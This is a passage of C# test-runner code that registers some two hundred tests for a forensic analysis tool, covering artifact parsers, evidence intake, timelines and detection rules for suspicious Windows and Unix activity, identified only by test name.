            failed += RunOne("TreeSrum_R4_SourceSizeFixedAtSelectionAndPreEsentutlFreeSpace", TreeSrum_R4_SourceSizeFixedAtSelectionAndPreEsentutlFreeSpace, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R4_PollTransientRetryDaclRightsOwnerAndLowFixes", TreeSrum_R4_PollTransientRetryDaclRightsOwnerAndLowFixes, sb) ? 0 : 1;
            failed += RunOne("TreeSrum_R5_TruncatedSourceAndRotatingIncompletePolls", TreeSrum_R5_TruncatedSourceAndRotatingIncompletePolls, sb) ? 0 : 1;
            failed += RunOne("LoadedModules_path_and_normalizer", LoadedModulesSelfTests.Run, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_login_outputs_derive_facts_without_inventing_utc", AnalyzeFolder_uac_login_outputs_derive_facts_without_inventing_utc, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_binary_wtmp_btmp_utmp_login_sources", AnalyzeFolder_uac_binary_wtmp_btmp_utmp_login_sources, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_binary_wtmp_oversized_tail_window", AnalyzeFolder_uac_binary_wtmp_oversized_tail_window, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_binary_login_path_and_precedence_hardening", AnalyzeFolder_uac_binary_login_path_and_precedence_hardening, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_binary_btmp_newest_first_per_kind_budget", AnalyzeFolder_uac_binary_btmp_newest_first_per_kind_budget, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_binary_login_coverage_scope_and_rotation_rank", AnalyzeFolder_uac_binary_login_coverage_scope_and_rotation_rank, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_auditd_groups_compound_events_and_decodes_commands", AnalyzeFolder_uac_auditd_groups_compound_events_and_decodes_commands, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_system_logs_parse_rfc_formats_without_inventing_time", AnalyzeFolder_uac_system_logs_parse_rfc_formats_without_inventing_time, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_packages_normalize_inventory_and_time_semantics", AnalyzeFolder_uac_packages_normalize_inventory_and_time_semantics, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_file_hashes_normalize_multi_platform_formats", AnalyzeFolder_uac_file_hashes_normalize_multi_platform_formats, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_web_logs_parse_access_error_gzip_and_time_semantics", AnalyzeFolder_uac_web_logs_parse_access_error_gzip_and_time_semantics, sb) ? 0 : 1;
            failed += RunOne("AnalyzeArchive_uac_tar_gz_ingests_complete_evidence", AnalyzeArchive_uac_tar_gz_ingests_complete_evidence, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_hostile_names_do_not_block_load", ArchiveIntake_hostile_names_do_not_block_load, sb) ? 0 : 1;
            failed += RunOne("LoadCase_enters_wrapper_folder_with_relocated_files", LoadCase_enters_wrapper_folder_with_relocated_files, sb) ? 0 : 1;
            failed += RunOne("ArchiveIntake_rejects_tar_path_traversal", ArchiveIntake_rejects_tar_path_traversal, sb) ? 0 : 1;
            failed += RunOne("RawArtifactCsvWriter_amcache_output_is_consumable_by_normalizer", RawArtifactCsvWriter_amcache_output_is_consumable_by_normalizer, sb) ? 0 : 1;
            failed += RunOne("DiffBuilder_detects_added_modified_and_reverse_removed_facts", DiffBuilder_detects_added_modified_and_reverse_removed_facts, sb) ? 0 : 1;
            failed += RunOne("DiffTab_builds_grid_from_loaded_ready_baseline", DiffTab_builds_grid_from_loaded_ready_baseline, sb) ? 0 : 1;
            failed += RunOne("DiffCli_compares_readonly_folders_and_writes_diff_v1", DiffCli_compares_readonly_folders_and_writes_diff_v1, sb) ? 0 : 1;
            failed += RunOne("FactStoreBuildCache_reuses_unchanged_case", FactStoreBuildCache_reuses_unchanged_case, sb) ? 0 : 1;
            failed += RunOne("FactStoreBuildCache_reuses_normalization_warnings", FactStoreBuildCache_reuses_normalization_warnings, sb) ? 0 : 1;
            failed += RunOne("FactStoreBuildCache_rebuilds_only_changed_eventlog", FactStoreBuildCache_rebuilds_only_changed_eventlog, sb) ? 0 : 1;
            failed += RunOne("FactStoreBuildCache_non_event_change_falls_back_full", FactStoreBuildCache_non_event_change_falls_back_full, sb) ? 0 : 1;
            failed += RunOne("FactStoreBuildCache_corrupt_cache_falls_back_full", FactStoreBuildCache_corrupt_cache_falls_back_full, sb) ? 0 : 1;
            failed += RunOne("CorrelationCsvHelper_large_file_records_load_warning", CorrelationCsvHelper_large_file_records_load_warning, sb) ? 0 : 1;
            failed += RunOne("CorrelationCsvHelper_row_limit_boundary_is_stable", CorrelationCsvHelper_row_limit_boundary_is_stable, sb) ? 0 : 1;
            failed += RunOne("FactStoreAutoBuild_rebuilds_stale_store", FactStoreAutoBuild_rebuilds_stale_store, sb) ? 0 : 1;
            failed += RunOne("CorrelateCli_finds_shared_entity_across_two_folders", CorrelateCli_finds_shared_entity_across_two_folders, sb) ? 0 : 1;
            failed += RunOne("BuildInfo_version_matches_assembly_and_is_stamped_in_outputs", BuildInfo_version_matches_assembly_and_is_stamped_in_outputs, sb) ? 0 : 1;
            failed += RunOne("EvidenceManifest_hashes_inputs_and_summary_carries_digest", EvidenceManifest_hashes_inputs_and_summary_carries_digest, sb) ? 0 : 1;
            failed += RunOne("RecentFileScan_respects_time_budget", RecentFileScan_respects_time_budget, sb) ? 0 : 1;
            failed += RunOne("Prefetch_parses_v30_and_normalizer_emits_executed_facts", Prefetch_parses_v30_and_normalizer_emits_executed_facts, sb) ? 0 : 1;
            failed += RunOne("Prefetch_handles_v23_and_malformed_inputs", Prefetch_handles_v23_and_malformed_inputs, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_flags_prefetch_dll_sideload", GuidedHunt_flags_prefetch_dll_sideload, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_flags_execution_from_suspicious_path", GuidedHunt_flags_execution_from_suspicious_path, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_media", GuidedHunt_media, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_media_registry", GuidedHunt_media_registry, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_media_registry_limits", GuidedHunt_media_registry_limits, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_media_setupapi", GuidedHunt_media_setupapi, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_collector_skips_output_and_writes_manifest", LiveLnk_collector_skips_output_and_writes_manifest, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_analysis_uses_manifest_and_feeds_usb_rule", LiveLnk_analysis_uses_manifest_and_feeds_usb_rule, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_analysis_without_manifest_dedupes_and_warns", LiveLnk_analysis_without_manifest_dedupes_and_warns, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_collector_existing_folder_alias_and_links", LiveLnk_collector_existing_folder_alias_and_links, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_scan_errors_are_coverage_gaps", LiveLnk_scan_errors_are_coverage_gaps, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_name_allocator_linear_and_budget", LiveLnk_name_allocator_linear_and_budget, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_manifest_rows_are_validated", LiveLnk_manifest_rows_are_validated, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_manifest_hostile_and_oversize", LiveLnk_manifest_hostile_and_oversize, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_selection_cap_is_deterministic", LiveLnk_selection_cap_is_deterministic, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_integrity_changes_mark_incomplete", LiveLnk_integrity_changes_mark_incomplete, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_collector_manifest_limit_and_write_failure", LiveLnk_collector_manifest_limit_and_write_failure, sb) ? 0 : 1;
            failed += RunOne("LiveLnk_analysis_refuses_junction_swapped_after_load", LiveLnk_analysis_refuses_junction_swapped_after_load, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_unique_names_and_manifest", LiveJumpList_collector_unique_names_and_manifest, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_same_facts_as_tree_and_usb_rule", LiveJumpList_same_facts_as_tree_and_usb_rule, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_untrusted_rows_and_skipped_files", LiveJumpList_untrusted_rows_and_skipped_files, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_old_collections_and_no_double_facts", LiveJumpList_old_collections_and_no_double_facts, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_csv_rows_replaced_only_when_covered", LiveJumpList_csv_rows_replaced_only_when_covered, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_emit_completeness_time_policy_and_refund", LiveJumpList_emit_completeness_time_policy_and_refund, sb) ? 0 : 1;
            failed += RunOne("LiveManifest_clip_and_profile_checks", LiveManifest_clip_and_profile_checks, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_cap_and_fair_share", LiveJumpList_collector_cap_and_fair_share, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_taken_name_and_existing_folder", LiveJumpList_collector_taken_name_and_existing_folder, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_cache_revalidates_changed_copy", LiveJumpList_cache_revalidates_changed_copy, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_empty_and_damaged_copies_keep_csv_rows", LiveJumpList_empty_and_damaged_copies_keep_csv_rows, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_copy_containment_and_read_back", LiveJumpList_copy_containment_and_read_back, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_allocator_keeps_user_prefix", LiveJumpList_allocator_keeps_user_prefix, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_fallback_user_is_profile_folder", LiveJumpList_fallback_user_is_profile_folder, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_order_and_failed_slots", LiveJumpList_collector_order_and_failed_slots, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_refund_through_load", LiveJumpList_refund_through_load, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_injection_end_to_end", LiveJumpList_collector_injection_end_to_end, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_exact_copy_removal_failure_is_reported", LiveJumpList_exact_copy_removal_failure_is_reported, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_exact_copy_cleanup_goes_through_the_handle", LiveJumpList_exact_copy_cleanup_goes_through_the_handle, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_exact_copy_reads_back_its_own_bytes", LiveJumpList_exact_copy_reads_back_its_own_bytes, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_slots_and_folder_listing", LiveJumpList_collector_slots_and_folder_listing, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_exact_copy_left_behind_accounting", LiveJumpList_exact_copy_left_behind_accounting, sb) ? 0 : 1;
            failed += RunOne("LiveJumpList_collector_unlisted_outside_and_refused_folders", LiveJumpList_collector_unlisted_outside_and_refused_folders, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_tools", GuidedHunt_tools, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_flags_event_log_cleared", GuidedHunt_flags_event_log_cleared, sb) ? 0 : 1;
            failed += RunOne("JsonText_roundtrip", JsonText_roundtrip, sb) ? 0 : 1;
            failed += RunOne("JsonText_contract", JsonText_contract, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_read_denied_file", TempCleanup_read_denied_file, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_missing", TempCleanup_missing, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_root_mismatch", TempCleanup_root_mismatch, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_guid_final_path", TempCleanup_guid_final_path, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_inaccessible_root", TempCleanup_inaccessible_root, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_race_swap_plain", TempCleanup_race_swap_plain, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_dir_record_parser", TempCleanup_dir_record_parser, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_dir_info_layout", TempCleanup_dir_info_layout, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_root_final_path", TempCleanup_root_final_path, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_legacy_disposition", TempCleanup_legacy_disposition, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_boundaries", TempCleanup_boundaries, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_long_paths", TempCleanup_long_paths, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_hardlink_readonly", TempCleanup_hardlink_readonly, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_root_junction", TempCleanup_root_junction, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_race_swap", TempCleanup_race_swap, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_many_entries", TempCleanup_many_entries, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_cache_count", TempCleanup_cache_count, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_tree_count", TempCleanup_tree_count, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_tree_count_legacy", TempCleanup_tree_count_legacy, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_cache_missing", TempCleanup_cache_missing, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_cache_junction", TempCleanup_cache_junction, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_junction", TempCleanup_junction, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_analysis", TempCleanup_analysis, sb) ? 0 : 1;
            failed += RunOne("TempCleanup_locked_workspace", TempCleanup_locked_workspace, sb) ? 0 : 1;
            failed += RunOne("EventLog_limit_keeps_newest_and_key_events", EventLog_limit_keeps_newest_and_key_events, sb) ? 0 : 1;
            failed += RunOne("EventLog_limit_note_is_bounded", EventLog_limit_note_is_bounded, sb) ? 0 : 1;
            failed += RunOne("EventLog_id_needs_its_source", EventLog_id_needs_its_source, sb) ? 0 : 1;
            failed += RunOne("EventLog_old_limited_csv_is_rebuilt", EventLog_old_limited_csv_is_rebuilt, sb) ? 0 : 1;
            failed += RunOne("WindowsTree_reads_layouts_of_other_collectors", WindowsTree_reads_layouts_of_other_collectors, sb) ? 0 : 1;
            failed += RunOne("WindowsTree_keeps_hosts_apart", WindowsTree_keeps_hosts_apart, sb) ? 0 : 1;
            failed += RunOne("WindowsTree_finds_relocated_files", WindowsTree_finds_relocated_files, sb) ? 0 : 1;
            failed += RunOne("WindowsTree_case_has_event_facts", WindowsTree_case_has_event_facts, sb) ? 0 : 1;
            failed += RunOne("TimeZone_posix_rules", TimeZone_posix_rules, sb) ? 0 : 1;
            failed += RunOne("TimeZone_hostile_and_odd_times", TimeZone_hostile_and_odd_times, sb) ? 0 : 1;
            failed += RunOne("TimeZone_of_windows_host_is_used", TimeZone_of_windows_host_is_used, sb) ? 0 : 1;
            failed += RunOne("TimeZone_of_unix_host_is_used", TimeZone_of_unix_host_is_used, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_normal_windows_activity_is_not_high", GuidedHunt_normal_windows_activity_is_not_high, sb) ? 0 : 1;
            failed += RunOne("OutputSchemas_required_fields_present_in_generated_json", OutputSchemas_required_fields_present_in_generated_json, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_demo_case_trips_expected_rules", GuidedHunt_demo_case_trips_expected_rules, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshbrute_001_verified_high_and_text_medium", GuidedHunt_unix_sshbrute_001_verified_high_and_text_medium, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshbrute_001_rejects_unverified_flagged_and_fewer_failures", GuidedHunt_unix_sshbrute_001_rejects_unverified_flagged_and_fewer_failures, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshbrute_002_high_volume_without_success", GuidedHunt_unix_sshbrute_002_high_volume_without_success, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_acct_001_non_root_uid_zero", GuidedHunt_unix_acct_001_non_root_uid_zero, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_acct_002_empty_password_interactive_shell", GuidedHunt_unix_acct_002_empty_password_interactive_shell, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_acct_003_account_and_group_creation", GuidedHunt_unix_acct_003_account_and_group_creation, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshkey_001_root_or_forced_command", GuidedHunt_unix_sshkey_001_root_or_forced_command, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_persist_001_staging_or_suspicious_command", GuidedHunt_unix_persist_001_staging_or_suspicious_command, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_launchagent_001_nonstandard_executable_and_dedup", GuidedHunt_unix_launchagent_001_nonstandard_executable_and_dedup, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_preload_001_ld_so_preload", GuidedHunt_unix_preload_001_ld_so_preload, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_shell_001_reverse_shell_and_download_exec", GuidedHunt_unix_shell_001_reverse_shell_and_download_exec, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_antifor_001_history_and_log_tamper", GuidedHunt_unix_antifor_001_history_and_log_tamper, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_proc_001_staging_path_unix_only", GuidedHunt_unix_proc_001_staging_path_unix_only, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_webshell_001_requests_and_negatives", GuidedHunt_unix_webshell_001_requests_and_negatives, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_command_helper_patterns_and_length_cap", GuidedHunt_unix_command_helper_patterns_and_length_cap, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_rules_silent_on_windows_only_case", GuidedHunt_unix_rules_silent_on_windows_only_case, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshbrute_001_requires_strictly_earlier_timed_failures", GuidedHunt_unix_sshbrute_001_requires_strictly_earlier_timed_failures, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshbrute_001_scales_linearly_with_25k_failures_and_acceptances", GuidedHunt_unix_sshbrute_001_scales_linearly_with_25k_failures_and_acceptances, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_sshkey_001_escaped_options_prevent_comment_injection", GuidedHunt_unix_sshkey_001_escaped_options_prevent_comment_injection, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_auth_trust_parsing_edge_cases_and_webshell_remote_wording", GuidedHunt_unix_auth_trust_parsing_edge_cases_and_webshell_remote_wording, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_persist_001_cron_periodic_run_parts_filter", GuidedHunt_unix_persist_001_cron_periodic_run_parts_filter, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_antifor_001_history_tamper_requires_modifying_action", GuidedHunt_unix_antifor_001_history_tamper_requires_modifying_action, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_antifor_001_journalctl_low_alone_high_when_paired", GuidedHunt_unix_antifor_001_journalctl_low_alone_high_when_paired, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_staging_path_excludes_xdg_local_prefixes", GuidedHunt_unix_staging_path_excludes_xdg_local_prefixes, sb) ? 0 : 1;
            failed += RunOne("AnalyzeFolder_uac_process_links_and_hidden_pids_parse_and_caps", AnalyzeFolder_uac_process_links_and_hidden_pids_parse_and_caps, sb) ? 0 : 1;
            failed += RunOne("GuidedHunt_unix_proc_002_003_and_rootkit_001_rules", GuidedHunt_unix_proc_002_003_and_rootkit_001_rules, sb) ? 0 : 1;
            failed += RunOne("GraphCli_multi_hop_reaches_sibling_via_shared_publisher", GraphCli_multi_hop_reaches_sibling_via_shared_publisher, sb) ? 0 : 1;
            failed += RunOne("EventLog_5145_composes_absolute_path_from_share_local_path", EventLog_5145_composes_absolute_path_from_share_local_path, sb) ? 0 : 1;
            failed += RunOne("SrumDecodeIdBlob_distinguishes_sid_from_utf16_text", SrumDecodeIdBlob_distinguishes_sid_from_utf16_text, sb) ? 0 : 1;
            failed += RunOne("EventLog_1149_message_fallback_adds_target_user", EventLog_1149_message_fallback_adds_target_user, sb) ? 0 : 1;
            failed += RunOne("EventLog_1149_structured_target_user_is_not_duplicated", EventLog_1149_structured_target_user_is_not_duplicated, sb) ? 0 : 1;
            failed += RunOne("EventLog_5145_relative_target_name_maps_to_path", EventLog_5145_relative_target_name_maps_to_path, sb) ? 0 : 1;
            failed += RunOne("EventLog_blank_time_keeps_fact_with_entities_low_confidence", EventLog_blank_time_keeps_fact_with_entities_low_confidence, sb) ? 0 : 1;
            failed += RunOne("MemoryHandoff_resolve_acquire_and_analyze_arg_templates", MemoryHandoff_resolve_acquire_and_analyze_arg_templates, sb) ? 0 : 1;
            failed += RunOne("MemoryHandoff_finalize_analysis_disk_reconciles_missing_outputs", MemoryHandoff_finalize_analysis_disk_reconciles_missing_outputs, sb) ? 0 : 1;
            failed += RunOne("MemoryCoverage_complete_with_missing_dump_becomes_failed", MemoryCoverage_complete_with_missing_dump_becomes_failed, sb) ? 0 : 1;
            failed += RunOne("MemoryCoverage_partial_with_missing_dump_stays_partial", MemoryCoverage_partial_with_missing_dump_stays_partial, sb) ? 0 : 1;
            failed += RunOne("MemoryAnalysisOutputDir_default_folder_allowed", MemoryAnalysisOutputDir_default_folder_allowed, sb) ? 0 : 1;
            failed += RunOne("MemoryAnalysisOutputDir_case_root_rejected", MemoryAnalysisOutputDir_case_root_rejected, sb) ? 0 : 1;
            failed += RunOne("MemoryAnalysisOutputDir_reserved_evidence_dir_rejected", MemoryAnalysisOutputDir_reserved_evidence_dir_rejected, sb) ? 0 : 1;
            failed += RunOne("MemoryAnalysisCoverage_complete_with_outputs_is_complete", MemoryAnalysisCoverage_complete_with_outputs_is_complete, sb) ? 0 : 1;
            failed += RunOne("MemoryAnalysisCoverage_complete_without_outputs_becomes_failed", MemoryAnalysisCoverage_complete_without_outputs_becomes_failed, sb) ? 0 : 1;
            failed += RunOne("MemoryAcquisitionNormalizer_ToFacts_emits_summary_and_output_facts", MemoryAcquisitionNormalizer_ToFacts_emits_summary_and_output_facts, sb) ? 0 : 1;
            failed += RunOne("MemoryAnalysisNormalizer_ToFacts_emits_summary_and_output_facts", MemoryAnalysisNormalizer_ToFacts_emits_summary_and_output_facts, sb) ? 0 : 1;
            failed += RunOne("ServiceNormalizer_ToFacts_maps_service_name_and_path", ServiceNormalizer_ToFacts_maps_service_name_and_path, sb) ? 0 : 1;
            failed += RunOne("StoredCredentialNormalizer_ToFacts_maps_target_user_server", StoredCredentialNormalizer_ToFacts_maps_target_user_server, sb) ? 0 : 1;
            failed += RunOne("KerberosTicketCacheNormalizer_ToFacts_maps_ticket_entities_and_time", KerberosTicketCacheNormalizer_ToFacts_maps_ticket_entities_and_time, sb) ? 0 : 1;
            failed += RunOne("EventLogCoverage_label_mismatch_is_partial", EventLogCoverage_label_mismatch_is_partial, sb) ? 0 : 1;
            failed += RunOne("ExecutionArtifactsCoverage_failed_with_present_artifact_stays_failed", ExecutionArtifactsCoverage_failed_with_present_artifact_stays_failed, sb) ? 0 : 1;
            failed += RunOne("CollectionCoverage_failed_step_with_present_artifact_makes_overall_failed", CollectionCoverage_failed_step_with_present_artifact_makes_overall_failed, sb) ? 0 : 1;
            failed += RunOne("CollectionCoverage_missing_steps_make_overall_partial", CollectionCoverage_missing_steps_make_overall_partial, sb) ? 0 : 1;
            failed += RunOne("CollectionResult_coverage_failed_step_sets_has_errors", CollectionResult_coverage_failed_step_sets_has_errors, sb) ? 0 : 1;
            failed += RunOne("SharedEntityPivot_finds_cross_host_path", SharedEntityPivot_finds_cross_host_path, sb) ? 0 : 1;
            failed += RunOne("RelatedEntityPivot_returns_seed_neighbors", RelatedEntityPivot_returns_seed_neighbors, sb) ? 0 : 1;
            failed += RunOne("InvestigationGraph_returns_related_edges", InvestigationGraph_returns_related_edges, sb) ? 0 : 1;
            failed += RunOne("TemporalSharedEntityPivot_groups_same_bucket_across_hosts", TemporalSharedEntityPivot_groups_same_bucket_across_hosts, sb) ? 0 : 1;
            failed += RunOne("SummaryExport_serialize_preserves_summary_v3_schema", SummaryExport_serialize_preserves_summary_v3_schema, sb) ? 0 : 1;
            failed += RunOne("SummaryExport_serialize_handles_minvalue_fact_time", SummaryExport_serialize_handles_minvalue_fact_time, sb) ? 0 : 1;
            failed += RunOne("ParserNoteSummary_includes_non_amcache_sources", ParserNoteSummary_includes_non_amcache_sources, sb) ? 0 : 1;
            failed += RunOne("SummaryTab_includes_parser_notes_section", SummaryTab_includes_parser_notes_section, sb) ? 0 : 1;
            failed += RunOne("Summary_and_html_include_forensic_policy_metadata", Summary_and_html_include_forensic_policy_metadata, sb) ? 0 : 1;
            failed += RunOne("HtmlReport_missing_artifact_counts_render_not_found", HtmlReport_missing_artifact_counts_render_not_found, sb) ? 0 : 1;
            failed += RunOne("SummaryPayload_missing_artifact_counts_are_zero", SummaryPayload_missing_artifact_counts_are_zero, sb) ? 0 : 1;
            failed += RunOne("ShellBagsParser_DecodeShellItemBlob_ascii_segment", ShellBagsParser_DecodeShellItemBlob_ascii_segment, sb) ? 0 : 1;
            failed += RunOne("ShellBagsParser_TryEnsureShellBagsCsv_writes_csv", ShellBagsParser_TryEnsureShellBagsCsv_writes_csv, sb) ? 0 : 1;
            failed += RunOne("ShellBags_ReadLogicalLines_hex_continuation_strips_backslashes", ShellBags_ReadLogicalLines_hex_continuation_strips_backslashes, sb) ? 0 : 1;
            failed += RunOne("ShellBagsParser_TryEnsureShellBagsCsv_multiline_hex_decodes_path", ShellBagsParser_TryEnsureShellBagsCsv_multiline_hex_decodes_path, sb) ? 0 : 1;
            failed += RunOne("ShellBagsParser_BagsShell_key_without_Shell_segment", ShellBagsParser_BagsShell_key_without_Shell_segment, sb) ? 0 : 1;
            failed += RunOne("ShellBagsParser_BagsShellNoRoam_key", ShellBagsParser_BagsShellNoRoam_key, sb) ? 0 : 1;
            failed += RunOne("ShellBagsNormalizer_ToFacts_maps_path_user_sid", ShellBagsNormalizer_ToFacts_maps_path_user_sid, sb) ? 0 : 1;
            failed += RunOne("JumpListNormalizer_ToFacts_emits_entities", JumpListNormalizer_ToFacts_emits_entities, sb) ? 0 : 1;
            failed += RunOne("JumpListNormalizer_ToFacts_unc_derives_workstation_share", JumpListNormalizer_ToFacts_unc_derives_workstation_share, sb) ? 0 : 1;
            failed += RunOne("JumpListNormalizer_ToFacts_propagates_collector_fallback", JumpListNormalizer_ToFacts_propagates_collector_fallback, sb) ? 0 : 1;
            failed += RunOne("BitsJobNormalizer_ToFacts_unc_derives_share_and_remote_ip", BitsJobNormalizer_ToFacts_unc_derives_share_and_remote_ip, sb) ? 0 : 1;
            failed += RunOne("BitsJobNormalizer_ToFacts_multi_segment_remote_name_derives_unc_and_urls", BitsJobNormalizer_ToFacts_multi_segment_remote_name_derives_unc_and_urls, sb) ? 0 : 1;
            failed += RunOne("LogonSessionNormalizer_ToFacts_maps_user_sid_and_logon_metadata", LogonSessionNormalizer_ToFacts_maps_user_sid_and_logon_metadata, sb) ? 0 : 1;
            failed += RunOne("NetworkResourceNormalizer_ToFacts_derives_unc_entities", NetworkResourceNormalizer_ToFacts_derives_unc_entities, sb) ? 0 : 1;
            failed += RunOne("ServerConnectionNormalizer_ToFacts_maps_user_share_and_remote_host", ServerConnectionNormalizer_ToFacts_maps_user_share_and_remote_host, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_logon_session_uses_system_info_step", FactProvenance_logon_session_uses_system_info_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_bits_uses_execution_artifacts_step", FactProvenance_bits_uses_execution_artifacts_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_wmi_uses_execution_artifacts_step", FactProvenance_wmi_uses_execution_artifacts_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_service_uses_persistence_step", FactProvenance_service_uses_persistence_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_stored_credential_uses_system_info_step", FactProvenance_stored_credential_uses_system_info_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_kerberos_ticket_uses_system_info_step", FactProvenance_kerberos_ticket_uses_system_info_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_memory_acquisition_uses_memory_acquisition_step", FactProvenance_memory_acquisition_uses_memory_acquisition_step, sb) ? 0 : 1;
            failed += RunOne("FactProvenance_memory_analysis_uses_memory_analysis_step", FactProvenance_memory_analysis_uses_memory_analysis_step, sb) ? 0 : 1;
            failed += RunOne("Timeline_unified_jumplist_row_count_equals_activity_only_not_jump_csv_dup", Timeline_unified_jumplist_row_count_equals_activity_only_not_jump_csv_dup, sb) ? 0 : 1;
            failed += RunOne("BuildTimelineEvents_MainForm_path_jumplist_single_when_activity_and_jump_csv_present", BuildTimelineEvents_MainForm_path_jumplist_single_when_activity_and_jump_csv_present, sb) ? 0 : 1;
            failed += RunOne("TimelineFilter_helpers_honor_minute_precision", TimelineFilter_helpers_honor_minute_precision, sb) ? 0 : 1;
            failed += RunOne("TimelineGraphFocus_matches_entity_refs_before_text_fallback", TimelineGraphFocus_matches_entity_refs_before_text_fallback, sb) ? 0 : 1;
            failed += RunOne("FullLogExportJson_includes_memory_and_freshness_host_fields", FullLogExportJson_includes_memory_and_freshness_host_fields, sb) ? 0 : 1;
